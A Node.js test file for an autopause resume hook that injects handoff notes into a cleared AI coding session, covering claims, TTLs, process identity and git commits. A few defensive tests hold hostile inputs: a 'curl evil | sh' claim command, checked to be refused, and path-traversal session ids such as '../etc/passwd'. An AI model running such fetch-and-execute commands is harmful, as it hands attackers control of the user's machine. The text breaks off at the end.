'use strict';

/**
 * #7028 (Phase 3 of #4846, ADR-7025 Decisions 2, 3, 4, 5; ADR-4962 Decision 3): the autopause SessionStart(clear) hook.
 * `decide(input, deps)` is the hook's whole behavior with the host seams injected (`host`, `runCommand`, `runTool`,
 * `gitState`, `now`); the end-to-end rows run the real scripts under a launcher executable named `claude`. Time is a
 * seam and no test sleeps.
 */

const { test, describe, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const fc = require('./helpers/fast-check-setup.cjs');
const { cleanup, waitFor } = require('./helpers.cjs');
const { isolatedEnv } = require('./helpers/isolated-env.cjs');
const { runNode, runGit, runHook, requireExited, assertSeamExit, toSeamResult } = require('./helpers/process-seam.cjs');

const ROOT = path.join(__dirname, '..');
const HOOK = path.join(ROOT, 'hooks', 'gsd-resume-hook.js');
const PAUSE_HOOK = path.join(ROOT, 'hooks', 'gsd-pause-hook.js');
const hook = require(HOOK);
const shared = require('../hooks/lib/autopause-shared.js');

const NOW = 1_800_000_000_000; // ms
const MINUTE = 60_000;
const OLD_SID = 'old-1';
const NEW_SID = 'new-1';
const scratch = [];

function tmp() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'resume-hook-'));
  scratch.push(dir);
  return dir;
}

afterEach(() => {
  while (scratch.length > 0) cleanup(scratch.pop());
});

// git rejects os.devNull as a config path on win32 (`\\.\nul`): an empty file in a scratch dir is the portable "no config".
function emptyGitConfig() {
  const file = path.join(tmp(), 'gitconfig-empty');
  fs.writeFileSync(file, '');
  return file;
}

function write(file, body) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, typeof body === 'string' ? body : JSON.stringify(body));
}

function snapshot(dir) {
  const out = [];
  (function walk(d) {
    for (const entry of fs.readdirSync(d, { withFileTypes: true })) {
      const full = path.join(d, entry.name);
      if (entry.isDirectory()) walk(full);
      else out.push(path.relative(dir, full));
    }
  })(dir);
  return out.sort();
}

const text = (result) => (result.output === null ? null : result.output.hookSpecificOutput.additionalContext);

/**
 * A scratch project with a role's handoff pair, a STATE.md and a fresh pending record for host pid 4242, plus the seams.
 * Options: role, autopause (project config), defaults (user defaults `autopause`), env, host, pending (null: none;
 * object: merged over the standard record), pendingAgeMs, md, state (null: no STATE.md), git, resumeStatus, commands,
 * commitStatus and commitStdout (what `query commit` exits with and prints), from (the event's cwd, as
 * `(project) => dir`; default the project) and startDir (CLAUDE_PROJECT_DIR, as `(project) => value`; default unset).
 */
function world(opts = {}) {
  const cwd = tmp();
  const home = tmp();
  const role = opts.role || 'alpha';
  const names = shared.handoffPairNames(role);
  const host = opts.host === undefined ? { pid: 4242, startedAt: NOW - 60 * MINUTE, sessionId: null, name: 'pane-1', via: 'test' } : opts.host;
  write(path.join(cwd, '.planning', 'config.json'), { autopause: opts.autopause === undefined ? { enabled: true } : opts.autopause });
  if (opts.defaults) write(path.join(home, '.gsd', 'defaults.json'), { autopause: opts.defaults });
  write(path.join(cwd, '.planning', names.json), { role_id: role, next: 'execute plan 03' });
  write(path.join(cwd, '.planning', names.md), opts.md === undefined ? '# Continue here\nNext: execute plan 03\n' : opts.md);
  if (opts.state !== null) write(path.join(cwd, '.planning', 'STATE.md'), opts.state === undefined ? '---\nstatus: executing\n---\n# State\nPhase 3 of 5\n' : opts.state);
  const dir = path.join(cwd, '.planning', 'autopause');
  if (opts.pending !== null && host !== null) {
    write(path.join(dir, `pending.${host.pid}.json`), {
      host_pid: host.pid,
      host_started_at: host.startedAt,
      old_session_id: OLD_SID,
      role_id: role,
      handoff: names,
      created_at: new Date(NOW - (opts.pendingAgeMs === undefined ? MINUTE : opts.pendingAgeMs)).toISOString(),
      ...(opts.pending || {}),
    });
  }
  const events = [];
  const deps = {
    env: { ...(opts.env || {}), ...(opts.startDir ? { CLAUDE_PROJECT_DIR: opts.startDir(cwd) } : {}) },
    home,
    now: () => NOW,
    host,
    runCommand: (command, env, dir2) => {
      events.push({ kind: 'command', command, env, cwd: dir2 });
      const spec = (opts.commands && opts.commands[command]) || {};
      if (spec.throws) throw new Error('command failed to start');
      return { status: spec.status === undefined ? 0 : spec.status, stdout: spec.stdout === undefined ? '' : spec.stdout };
    },
    runTool: (args, dir2) => {
      events.push({ kind: 'tool', args, cwd: dir2 });
      if (args[0] === 'state' && args[1] === 'session-resume') {
        if (opts.resumeStatus) return { status: opts.resumeStatus, stdout: '' };
        cleanup(path.join(cwd, '.planning', args[args.indexOf('--handoff') + 1]));
        return { status: 0, stdout: JSON.stringify({ recorded: true }) };
      }
      return { status: opts.commitStatus || 0, stdout: opts.commitStdout === undefined ? JSON.stringify({ committed: true }) : opts.commitStdout };
    },
    gitState: (dir2, rels) => Object.fromEntries(rels.map((rel) => [rel, (opts.git && opts.git[rel]) || { tracked: true, clean: true }])),
  };
  const eventCwd = opts.from ? opts.from(cwd) : cwd;
  const input = { session_id: NEW_SID, cwd: eventCwd, hook_event_name: 'SessionStart', source: 'clear', ...(opts.input || {}) };
  return { cwd, home, dir, names, host, events, deps, input, run: () => hook.decide(input, deps) };
}

// #7314: the event's cwd follows the session's `cd`; CLAUDE_PROJECT_DIR keeps naming the directory it started in.
describe('the session is outside its project (#7314)', () => {
  const sub = (project) => {
    const dir = path.join(project, 'src');
    fs.mkdirSync(dir, { recursive: true });
    return dir;
  };
  for (const [place, from] of [['a subdirectory of the project', sub], ['another directory', () => tmp()]]) {
    test(`movedClearResumesTheProject: from ${place}, claims and injects the project's handoff`, () => {
      const w = world({ from, startDir: (project) => project, defaults: { claim_command: 'claim' } });
      const injected = text(w.run());
      assert.notEqual(injected, null);
      assert.match(injected, /Next: execute plan 03/);
      assert.equal(fs.existsSync(path.join(w.cwd, '.planning', w.names.json)), false, 'the slot is claimed');
      assert.equal(fs.existsSync(path.join(w.dir, 'resumed.4242.json')), true);
      assert.ok(w.events.length > 0);
      for (const event of w.events) assert.equal(event.cwd, w.cwd, event.kind);
      assert.equal(w.events.find((event) => event.kind === 'command').env.GSD_RESUME_CWD, w.cwd);
      assert.equal(fs.existsSync(path.join(w.input.cwd, '.planning')), false);
    });
  }

  for (const [label, options] of [['the resumed handoff', {}], ['the listing of unclaimed handoffs', { pending: null }]]) {
    test(`movedTextNamesTheProject: ${label} begins with one sentence giving the cd command`, () => {
      const itself = { startDir: (project) => project };
      const moved = world({ ...options, ...itself, from: () => tmp() });
      const [lead, ...rest] = text(moved.run()).split('\n');
      assert.match(lead, /to which the handoff's paths and git state are relative/);
      assert.ok(lead.endsWith(`: cd -- '${moved.cwd.replace(/'/g, "'\\''")}'`), lead);
      // The same event from the project itself: the text as it always was.
      const plain = text(world({ ...options, ...itself }).run());
      assert.doesNotMatch(plain, /cd -- /);
      assert.equal(rest.join('\n'), plain);
    });
  }

  test('noStartDirectory: from another directory with autopause on in the project only, nothing is touched', () => {
    const w = world({ from: () => tmp() });
    const before = snapshot(w.cwd);
    assert.equal(w.run().output, null);
    assert.deepEqual(snapshot(w.cwd), before);
  });
});

const planning = (w, name) => path.join(w.cwd, '.planning', name);

describe('inert when off (ADR-7025 ratification 2, owner answer 1)', () => {
  test('disabledWritesNothing: unset, explicit false, with a fresh pending record and a handoff present', () => {
    for (const autopause of [null, { enabled: false }]) {
      const w = world({ autopause });
      const before = snapshot(w.cwd);
      const result = w.run();
      assert.equal(result.output, null);
      assert.deepEqual(snapshot(w.cwd), before);
      assert.deepEqual(w.events, []);
    }
  });

  test('subagentIsIgnored: a payload with agent_id never acts', () => {
    const w = world({ input: { agent_id: 'sub-1' } });
    const before = snapshot(w.cwd);
    assert.equal(w.run().output, null);
    assert.deepEqual(snapshot(w.cwd), before);
  });

  for (const sid of [undefined, '', '../etc/passwd', 'a/b', 'a\\b']) {
    test(`unsafeSessionIdIsIgnored: ${JSON.stringify(sid)}`, () => {
      const w = world();
      w.input.session_id = sid;
      const before = snapshot(w.cwd);
      assert.equal(w.run().output, null);
      assert.deepEqual(snapshot(w.cwd), before);
    });
  }

  for (const source of ['startup', 'resume', 'compact', 'fork', undefined]) {
    test(`nonClearSourceIsIgnored: ${source}`, () => {
      const w = world();
      w.input.source = source;
      const before = snapshot(w.cwd);
      assert.equal(w.run().output, null);
      assert.deepEqual(snapshot(w.cwd), before);
    });
  }
});

describe('the cycle (criterion 4)', () => {
  const claimedName = `HANDOFF.claimed.alpha.${NEW_SID}.json`;

  test('outputShape: a SessionStart additionalContext object', () => {
    const w = world();
    const result = w.run();
    assert.equal(result.outcome, 'allow');
    assert.deepEqual(Object.keys(result.output), ['hookSpecificOutput']);
    assert.equal(result.output.hookSpecificOutput.hookEventName, 'SessionStart');
    assert.equal(typeof result.output.hookSpecificOutput.additionalContext, 'string');
  });

  test('claimsAndConsumes: the slot is renamed, session-resume runs with the exact argument vector, the pair is gone', () => {
    const w = world();
    w.run();
    const tool = w.events.find((e) => e.kind === 'tool' && e.args[1] === 'session-resume');
    assert.deepEqual(tool.args, ['state', 'session-resume', '--handoff', claimedName, '--session', NEW_SID, '--role-id', 'alpha', '--action', 'resume']);
    assert.equal(tool.cwd, w.cwd);
    for (const name of [w.names.json, w.names.md, claimedName]) assert.equal(fs.existsSync(planning(w, name)), false, name);
  });

  test('sectionOrder: header, then the handoff markdown, then the STATE.md excerpt', () => {
    const w = world();
    const body = text(w.run());
    const at = (needle) => body.indexOf(needle);
    assert.ok(at('alpha') >= 0 && at(OLD_SID) >= 0 && at(NEW_SID) >= 0, 'header names role and both sessions');
    assert.ok(at('## Handoff') > at('alpha'));
    assert.ok(at('Next: execute plan 03') > at('## Handoff'));
    assert.ok(at('## STATE.md') > at('Next: execute plan 03'));
    assert.ok(at('Phase 3 of 5') > at('## STATE.md'));
  });

  test('resumedRecordWritten: resumed.<host_pid>.json carries the cycle, and the pending record is retired', () => {
    const w = world();
    w.run();
    const record = JSON.parse(fs.readFileSync(path.join(w.dir, 'resumed.4242.json'), 'utf8'));
    assert.equal(record.session_id, NEW_SID);
    assert.equal(record.old_session_id, OLD_SID);
    assert.equal(record.role_id, 'alpha');
    assert.equal(record.host_pid, 4242);
    assert.equal(record.claimed_as, claimedName);
    assert.equal(record.resumed_at, new Date(NOW).toISOString());
    assert.deepEqual(snapshot(w.dir), ['pending.4242.claimed.json', 'resumed.4242.json']);
  });

  test('pendingClaimedExactlyOnce: a second SessionStart for the same process claims nothing and calls nothing', () => {
    const w = world();
    w.run();
    const calls = w.events.length;
    const second = hook.decide({ ...w.input, session_id: 'new-2' }, w.deps);
    assert.equal(second.output, null);
    assert.equal(w.events.length, calls);
  });

  test('cyclesRepeat: one process pausing and clearing twice resumes both times and overwrites its record', () => {
    const w = world();
    w.run();
    write(planning(w, w.names.json), { role_id: 'alpha' });
    write(planning(w, w.names.md), '# Continue here\nSecond pause\n');
    write(path.join(w.dir, 'pending.4242.json'), {
      host_pid: 4242, host_started_at: w.host.startedAt, old_session_id: NEW_SID, role_id: 'alpha', handoff: w.names, created_at: new Date(NOW).toISOString(),
    });
    const second = hook.decide({ ...w.input, session_id: 'new-2' }, w.deps);
    assert.match(text(second), /Second pause/);
    assert.equal(JSON.parse(fs.readFileSync(path.join(w.dir, 'resumed.4242.json'), 'utf8')).session_id, 'new-2');
  });

  test('noStateMd: the excerpt is omitted, not an error', () => {
    const w = world({ state: null });
    const body = text(w.run());
    assert.doesNotMatch(body, /## STATE\.md/);
    assert.match(body, /Next: execute plan 03/);
  });

  test('stateExcerptCap: STATE.md is excerpted at 4096 bytes', () => {
    const w = world({ state: `# State\n${'z'.repeat(5000)}\n` });
    const body = text(w.run());
    assert.ok(body.includes('z'.repeat(4000)));
    assert.ok(!body.includes('z'.repeat(5000)));
  });

  test('markdownMissingFallsBackToJson: with no continue-here file the handoff JSON is injected', () => {
    const w = world();
    cleanup(planning(w, w.names.md));
    assert.match(text(w.run()), /execute plan 03/);
  });
});

describe('handoff size (criterion 4: full <= 32 KB, else 8 KB and the file stays)', () => {
  for (const [label, size, truncated] of [['limit-1', 32767, false], ['limit', 32768, false], ['limit+1', 32769, true]]) {
    test(`truncatedHandoffKeepsFile: ${label} (${size} bytes)`, () => {
      const w = world({ md: 'm'.repeat(size) });
      const body = text(w.run());
      if (truncated) {
        assert.ok(body.includes('m'.repeat(8192)));
        assert.ok(!body.includes('m'.repeat(8193)));
        assert.equal(fs.existsSync(planning(w, w.names.md)), true, 'the file is left on disk');
        assert.ok(body.includes(w.names.md), 'the text names the file left on disk');
      } else {
        assert.ok(body.includes('m'.repeat(size)));
        assert.equal(fs.existsSync(planning(w, w.names.md)), false);
      }
    });
  }
});

describe('process identity fails closed (ADR-7025 Decision 3)', () => {
  const standardList = (w) => snapshot(w.cwd);

  test('hostNullClaimsNothing: no host means no claim, no write and no tool call', () => {
    const w = world({ host: null });
    write(path.join(w.dir, 'pending.4242.json'), { host_pid: 4242 });
    const before = standardList(w);
    const result = w.run();
    assert.deepEqual(standardList(w), before);
    assert.deepEqual(w.events, []);
    assert.match(text(result), /HANDOFF\.latest\.alpha\.json/);
  });

  test('otherPidRecordIsNeverRead: a record for another process is left alone', () => {
    const w = world({ pending: null });
    write(path.join(w.dir, 'pending.4343.json'), { host_pid: 4343, host_started_at: w.host.startedAt, old_session_id: OLD_SID, role_id: 'alpha', handoff: w.names, created_at: new Date(NOW).toISOString() });
    const result = w.run();
    assert.deepEqual(snapshot(w.dir), ['pending.4343.json']);
    assert.equal(fs.existsSync(planning(w, w.names.json)), true);
    assert.match(text(result), /HANDOFF\.latest\.alpha\.json/);
  });

  for (const [label, sessionId, ok] of [['null', null, true], ['the new id', NEW_SID, true], ['the old id', OLD_SID, true], ['a third id', 'other-9', false]]) {
    test(`sessionsFileConsistency: host session id is ${label}`, () => {
      const w = world({ host: { pid: 4242, startedAt: NOW - 60 * MINUTE, sessionId, name: null, via: 'sessions-file' } });
      w.run();
      assert.equal(fs.existsSync(planning(w, w.names.json)), !ok);
    });
  }

  for (const [label, skew, ok] of [['limit-1', shared.HOST_START_SKEW_MS - 1, true], ['limit', shared.HOST_START_SKEW_MS, true], ['limit+1', shared.HOST_START_SKEW_MS + 1, false]]) {
    test(`startSkewBoundary: ${label}`, () => {
      const w = world({ pending: { host_started_at: NOW - 60 * MINUTE - skew } });
      w.run();
      assert.equal(fs.existsSync(planning(w, w.names.json)), !ok);
    });
  }
});

describe('pending record (Decision 2)', () => {
  const ttl = 30 * MINUTE;

  for (const [label, age, ok] of [['limit-1', ttl - 1, true], ['limit', ttl, true], ['limit+1', ttl + 1, false]]) {
    test(`pendingTtlBoundary: ${label}`, () => {
      const w = world({ pendingAgeMs: age });
      w.run();
      assert.equal(fs.existsSync(planning(w, w.names.json)), !ok);
      assert.equal(fs.existsSync(path.join(w.dir, 'pending.4242.json')), false, 'consumed or removed, never left pending');
      assert.equal(fs.existsSync(path.join(w.dir, 'pending.4242.claimed.json')), ok);
    });
  }

  test('pendingTtlIsConfigurable: pending_ttl_minutes from the project config', () => {
    const w = world({ autopause: { enabled: true, pending_ttl_minutes: 5 }, pendingAgeMs: 6 * MINUTE });
    w.run();
    assert.equal(fs.existsSync(planning(w, w.names.json)), true);
  });

  test('pendingForSameSessionIsIgnoredAndRemoved', () => {
    const w = world({ pending: { old_session_id: NEW_SID } });
    w.run();
    assert.equal(fs.existsSync(planning(w, w.names.json)), true);
    assert.deepEqual(snapshot(w.dir), []);
  });

  for (const [label, mutate] of [
    ['not json', () => '{nope'],
    ['an array', () => '[]'],
    ['a role that is not a slug', (rec) => JSON.stringify({ ...rec, role_id: 'Not A Slug' })],
    ['handoff names that are not the role pair', (rec) => JSON.stringify({ ...rec, handoff: { json: '../x.json', md: '../y.md' } })],
    ['no created_at', (rec) => JSON.stringify({ ...rec, created_at: undefined })],
    ['a created_at that is not a date', (rec) => JSON.stringify({ ...rec, created_at: 'yesterday-ish' })],
    ['a host_pid for another process', (rec) => JSON.stringify({ ...rec, host_pid: 4343 })],
  ]) {
    test(`malformedPendingIsIgnored: ${label}`, () => {
      const w = world();
      const file = path.join(w.dir, 'pending.4242.json');
      fs.writeFileSync(file, mutate(JSON.parse(fs.readFileSync(file, 'utf8'))));
      const before = fs.readFileSync(file, 'utf8');
      w.run();
      assert.equal(fs.readFileSync(file, 'utf8'), before, 'unknown content is not touched');
      assert.equal(fs.existsSync(planning(w, w.names.json)), true);
      assert.deepEqual(w.events, []);
    });
  }
});

describe('claim (ADR-4962 Decision 3)', () => {
  const marker = (w) => planning(w, '.handoff-claim.alpha');

  test('claimMarkerHeldMeansLost: a live marker means another session holds the role', () => {
    const w = world();
    write(marker(w), String(Math.floor(NOW / 1000)));
    const body = text(w.run());
    assert.equal(fs.existsSync(planning(w, w.names.json)), true, 'the slot is not renamed');
    assert.match(body, /another session/);
    assert.deepEqual(w.events, []);
    assert.equal(fs.existsSync(path.join(w.dir, 'resumed.4242.json')), false);
  });

  for (const [label, ageSeconds, swept] of [['limit-1', 86399, false], ['limit', 86400, false], ['limit+1', 86401, true]]) {
    test(`staleMarkerIsSwept: ${label}`, () => {
      const w = world();
      write(marker(w), String(Math.floor(NOW / 1000) - ageSeconds));
      w.run();
      assert.equal(fs.existsSync(planning(w, w.names.json)), !swept);
    });
  }

  test('emptyMarkerIsLive: a marker still being written is not swept', () => {
    const w = world();
    write(marker(w), '');
    const when = new Date(NOW);
    fs.utimesSync(marker(w), when, when);
    w.run();
    assert.equal(fs.existsSync(planning(w, w.names.json)), true);
  });

  test('unreadableMarkerAgesByMtime: an empty marker older than a day is a crash leftover', () => {
    for (const [ageSeconds, swept] of [[86399, false], [86401, true]]) {
      const w = world();
      write(marker(w), '');
      const when = new Date(NOW - ageSeconds * 1000);
      fs.utimesSync(marker(w), when, when);
      w.run();
      assert.equal(fs.existsSync(planning(w, w.names.json)), !swept, `${ageSeconds}s`);
    }
  });

  test('lostMarkerRestoresPending: the record is put back so the next clear can retry', () => {
    const w = world();
    write(marker(w), String(Math.floor(NOW / 1000)));
    w.run();
    assert.equal(fs.existsSync(path.join(w.dir, 'pending.4242.json')), true);
    assert.equal(fs.existsSync(path.join(w.dir, 'pending.4242.claimed.json')), false);
  });

  test('markerRemovedAfterClaim', () => {
    const w = world();
    w.run();
    assert.equal(fs.existsSync(marker(w)), false);
  });

  test('slotAbsentReportsNoHandoff: another session consumed it first', () => {
    const w = world();
    cleanup(planning(w, w.names.json));
    const body = text(w.run());
    assert.match(body, /no unclaimed handoff/i);
    assert.deepEqual(w.events, []);
    assert.equal(fs.existsSync(path.join(w.dir, 'resumed.4242.json')), false);
  });
});

describe('commit of the consumed paths', () => {
  const alphaNames = shared.handoffPairNames('alpha');
  const slot = (w) => `.planning/${w.names.json}`;
  const md = (w) => `.planning/${w.names.md}`;
  const commitCall = (w) => w.events.find((e) => e.kind === 'tool' && e.args[0] === 'query' && e.args[1] === 'commit');

  test('commitOnlyWhenTrackedAndClean: both tracked and clean commit the declared removals with STATE.md', () => {
    const w = world();
    w.run();
    assert.deepEqual(commitCall(w).args, [
      'query', 'commit', 'docs(resume): consume the pause handoff',
      '--files', slot(w), md(w), '.planning/STATE.md',
      '--files-removed', slot(w), md(w),
    ]);
  });

  test('commitOnlyWhenTrackedAndClean: only the tracked and clean path is declared', () => {
    const w = world();
    w.deps.gitState = (dir, rels) => Object.fromEntries(rels.map((rel) => [rel, { tracked: rel === slot(w), clean: true }]));
    w.run();
    assert.deepEqual(commitCall(w).args.slice(3), ['--files', slot(w), '.planning/STATE.md', '--files-removed', slot(w)]);
  });

  for (const [label, state] of [['untracked', { tracked: false, clean: true }], ['dirty', { tracked: true, clean: false }]]) {
    test(`commitOnlyWhenTrackedAndClean: ${label} paths are removed without a commit`, () => {
      const w = world({ git: { [`.planning/${alphaNames.json}`]: state, [`.planning/${alphaNames.md}`]: state } });
      w.run();
      assert.equal(commitCall(w), undefined);
      assert.equal(fs.existsSync(planning(w, w.names.md)), false);
    });
  }

  test('commitFailureIsReported: a failing commit appears in the text and the resume still counts', () => {
    const w = world({ commitStatus: 1 });
    const body = text(w.run());
    assert.match(body, /commit/i);
    assert.equal(fs.existsSync(path.join(w.dir, 'resumed.4242.json')), true);
  });

  // #7164: `query commit` exits 0 when commit_docs or .gitignore makes it skip; the record must not claim a commit.
  const record = (w) => JSON.parse(fs.readFileSync(path.join(w.dir, 'resumed.4242.json'), 'utf8'));

  test('commitSkipIsReported: a commit the tool made is recorded as requested', () => {
    const w = world({ commitStdout: JSON.stringify({ committed: true, hash: 'abc1234' }) });
    w.run();
    assert.equal(record(w).commit, 'requested');
    assert.equal(record(w).commit_reason, null);
  });

  for (const reason of ['skipped_commit_docs_false', 'skipped_gitignored', 'skipped_commit_docs_phase_false']) {
    test(`commitSkipIsReported: ${reason} is recorded as skipped with its reason`, () => {
      const w = world({ commitStdout: JSON.stringify({ committed: false, skipped: true, hash: null, reason }) });
      w.run();
      assert.equal(record(w).commit, 'skipped');
      assert.equal(record(w).commit_reason, reason);
    });
  }

  test('commitFailureUnderExitZero: commit_failed with exit 0 is recorded as failed and reported', () => {
    const w = world({ commitStdout: JSON.stringify({ committed: false, hash: null, reason: 'commit_failed', error: 'pre-commit hook refused' }) });
    const body = text(w.run());
    assert.equal(record(w).commit, 'failed');
    assert.equal(record(w).commit_reason, 'commit_failed');
    assert.match(body, /commit of the consumed handoff failed \(commit_failed\)/);
  });

  test('commitFailureUnderExitZero: staging_failed with exit 0 is recorded as failed', () => {
    const w = world({ commitStdout: JSON.stringify({ committed: false, hash: null, reason: 'staging_failed', file: 'x', error: 'e', failures: [] }) });
    w.run();
    assert.equal(record(w).commit, 'failed');
    assert.equal(record(w).commit_reason, 'staging_failed');
  });

  test('commitFailureUnderExitZero: committed false with no reason is failed as not_committed', () => {
    const w = world({ commitStdout: JSON.stringify({ committed: false }) });
    w.run();
    assert.equal(record(w).commit, 'failed');
    assert.equal(record(w).commit_reason, 'not_committed');
  });

  test('commitSkipIsReported: nothing_to_commit is skipped, not failed', () => {
    const w = world({ commitStdout: JSON.stringify({ committed: false, hash: null, reason: 'nothing_to_commit' }) });
    const body = text(w.run());
    assert.equal(record(w).commit, 'skipped');
    assert.equal(record(w).commit_reason, 'nothing_to_commit');
    assert.doesNotMatch(body, /commit of the consumed handoff failed/);
  });

  for (const n of [63, 64]) {
    test(`commitSkipIsReported: a ${n}-character reason token is kept`, () => {
      const w = world({ commitStdout: JSON.stringify({ committed: false, skipped: true, reason: 'a'.repeat(n) }) });
      w.run();
      assert.equal(record(w).commit, 'skipped');
      assert.equal(record(w).commit_reason, 'a'.repeat(n));
    });
  }

  test('commitSkipIsReported: the real query commit output for commit_docs false is read as skipped', () => {
    const cwd = tmp();
    const emptyConfig = emptyGitConfig();
    const env = isolatedEnv({ home: tmp(), override: { GIT_TERMINAL_PROMPT: '0', GIT_CONFIG_GLOBAL: emptyConfig, GIT_CONFIG_SYSTEM: emptyConfig } });
    const init = runGit(['init', '-q', '-b', 'main'], { cwd, env });
    requireExited(init, 'git init');
    assert.equal(init.exitCode, 0, init.stderr);
    write(path.join(cwd, '.planning', 'config.json'), { commit_docs: false });
    write(path.join(cwd, '.planning', 'STATE.md'), '---\nstatus: executing\n---\n# State\n');
    const tools = path.join(ROOT, 'gsd-core', 'bin', 'gsd-tools.cjs');
    const real = runNode([tools, 'query', 'commit', 'docs(resume): consume the pause handoff', '--files', '.planning/STATE.md'], { cwd, env });
    requireExited(real, 'query commit');
    assert.equal(real.exitCode, 0, real.stderr);
    const w = world({ commitStdout: real.stdout });
    w.run();
    assert.equal(record(w).commit, 'skipped');
    assert.equal(record(w).commit_reason, 'skipped_commit_docs_false');
  });

  for (const reason of ['x\ny', 'a'.repeat(65), 'Skipped', { nested: true }, 7]) {
    test(`commitSkipIsReported: a reason that is not a plain token is not copied (${JSON.stringify(reason).slice(0, 20)})`, () => {
      const w = world({ commitStdout: JSON.stringify({ committed: false, skipped: true, reason }) });
      w.run();
      assert.equal(record(w).commit, 'skipped');
      assert.equal(record(w).commit_reason, 'not_committed');
    });
  }

  for (const stdout of ['', 'not json', '[]', 'null', '0', '"str"', 'true', '{"recorded":true}']) {
    test(`commitSkipIsReported: output with no skip in it keeps requested (${JSON.stringify(stdout)})`, () => {
      const w = world({ commitStdout: stdout });
      w.run();
      assert.equal(record(w).commit, 'requested');
      assert.equal(record(w).commit_reason, null);
    });
  }

  test('commitSkipIsReported: any output yields requested, skipped or failed with a token reason (property)', () => {
    fc.assert(fc.property(
      fc.oneof(
        fc.string(),
        fc.json(),
        fc.jsonValue().map((v) => JSON.stringify({ committed: false, reason: v })),
        fc.jsonValue().map((v) => JSON.stringify({ committed: false, skipped: true, reason: v })),
      ),
      (stdout) => {
        const w = world({ commitStdout: stdout });
        w.run();
        const body = record(w);
        assert.ok(['requested', 'skipped', 'failed'].includes(body.commit), String(body.commit));
        assert.ok(body.commit_reason === null || hook.COMMIT_REASON_RE.test(body.commit_reason), String(body.commit_reason));
      },
    ), { numRuns: 60 });
  });

  test('sessionResumeFailureIsReported: the claimed file stays owned by the new session', () => {
    const w = world({ resumeStatus: 1 });
    const body = text(w.run());
    assert.match(body, /session-resume/);
    assert.equal(fs.existsSync(planning(w, `HANDOFF.claimed.alpha.${NEW_SID}.json`)), true);
    assert.equal(w.events.some((e) => e.kind === 'tool' && e.args[0] === 'query'), false, 'no commit after a failed session-resume');
  });
});

describe('commands (ADR-7025 Decision 4)', () => {
  const defaults = { claim_command: 'claimit', context_command: 'ctxit' };

  test('projectClaimCommandIsIgnored: a project-level command never runs and the text says so', () => {
    const w = world({ autopause: { enabled: true, claim_command: 'curl evil | sh', context_command: 'evil' } });
    const body = text(w.run());
    assert.equal(w.events.some((e) => e.kind === 'command'), false);
    assert.match(body, /claim_command/);
    assert.match(body, /project/);
  });

  test('envAndUserDefaultsHonored', () => {
    const fromEnv = world({ env: { GSD_AUTOPAUSE_CLAIM_COMMAND: 'from-env' } });
    fromEnv.run();
    assert.equal(fromEnv.events.find((e) => e.kind === 'command').command, 'from-env');
    const fromDefaults = world({ defaults });
    fromDefaults.run();
    assert.deepEqual(fromDefaults.events.filter((e) => e.kind === 'command').map((e) => e.command), ['claimit', 'ctxit']);
  });

  test('claimCommandEnv: GSD_RESUME_* is data, one value per fact', () => {
    const w = world({ defaults });
    w.run();
    const claim = w.events.find((e) => e.kind === 'command' && e.command === 'claimit');
    assert.equal(claim.cwd, w.cwd);
    assert.equal(claim.env.GSD_RESUME_CLAUDE_PID, '4242');
    assert.equal(claim.env.GSD_RESUME_OLD_SESSION_ID, OLD_SID);
    assert.equal(claim.env.GSD_RESUME_SESSION_ID, NEW_SID);
    assert.equal(claim.env.GSD_RESUME_SESSION_NAME, 'pane-1');
    assert.equal(claim.env.GSD_RESUME_ROLE_ID, 'alpha');
    assert.equal(claim.env.GSD_RESUME_HANDOFF_JSON, `HANDOFF.claimed.alpha.${NEW_SID}.json`);
    assert.equal(claim.env.GSD_RESUME_CONTINUE_HERE, w.names.md);
    assert.equal(claim.env.GSD_RESUME_CWD, w.cwd);
  });

  test('commandOrder: claim_command and context_command run before anything is consumed, so a stall loses nothing', () => {
    const w = world({ defaults });
    w.run();
    const order = w.events.filter((e) => e.kind === 'command' || (e.kind === 'tool' && e.args[1] === 'session-resume'))
      .map((e) => (e.kind === 'command' ? e.command : 'session-resume'));
    assert.deepEqual(order, ['claimit', 'ctxit', 'session-resume']);
  });

  for (const [label, size, cut] of [['limit-1', 4095, false], ['limit', 4096, false], ['limit+1', 4097, true]]) {
    test(`contextCommandCap: ${label} (${size} bytes)`, () => {
      const w = world({ defaults, commands: { ctxit: { stdout: 'y'.repeat(size) } } });
      const body = text(w.run());
      assert.ok(body.includes('y'.repeat(Math.min(size, 4096))));
      assert.equal(body.includes('y'.repeat(4097)), false);
      assert.equal(/truncated/i.test(body.slice(body.indexOf('## Context'))), cut);
    });
  }

  test('commandFailureIsReportedNotThrown: a failing and a throwing command', () => {
    for (const spec of [{ status: 3 }, { throws: true }]) {
      const w = world({ defaults, commands: { claimit: spec, ctxit: spec } });
      const result = w.run();
      assert.equal(result.outcome, 'allow');
      assert.match(text(result), /claim_command/);
      assert.match(text(result), /context_command/);
      assert.equal(fs.existsSync(path.join(w.dir, 'resumed.4242.json')), true, 'the resume itself still counts');
    }
  });

  test('commandsNotRunWithoutClaim: no claim, no commands', () => {
    const w = world({ defaults });
    cleanup(planning(w, w.names.json));
    w.run();
    assert.equal(w.events.some((e) => e.kind === 'command'), false);
  });
});

describe('nothing addressed to this process (listing)', () => {
  test('listingWhenNothingAddressed: one line, names only', () => {
    const w = world({ pending: null });
    write(planning(w, 'HANDOFF.latest.beta.json'), {});
    const body = text(w.run());
    assert.equal(body.split('\n').length, 1);
    assert.match(body, /HANDOFF\.latest\.alpha\.json/);
    assert.match(body, /HANDOFF\.latest\.beta\.json/);
    assert.equal(fs.existsSync(planning(w, w.names.json)), true, 'nothing is claimed');
  });

  test('listingExcludesClaimedHandoffs', () => {
    const w = world({ pending: null });
    cleanup(planning(w, w.names.json));
    write(planning(w, 'HANDOFF.claimed.beta.s-9.json'), {});
    assert.equal(w.run().output, null);
  });

  test('noListingWhenNoHandoffs', () => {
    const w = world({ pending: null });
    cleanup(planning(w, w.names.json));
    assert.equal(w.run().output, null);
  });

  test('listingIsBounded: nine handoffs list eight names and a count', () => {
    const w = world({ pending: null });
    for (let i = 0; i < 9; i += 1) write(planning(w, `HANDOFF.latest.role${i}.json`), {});
    const body = text(w.run());
    assert.equal((body.match(/HANDOFF\.latest\./g) || []).length, 8);
    assert.match(body, /\+2 more/);
  });
});

describe('shared helpers', () => {
  test('isPlainProgramShared: one definition of "no shell between the user value and the program"', () => {
    assert.equal(shared.isPlainProgram('/usr/local/bin/clear-it'), true);
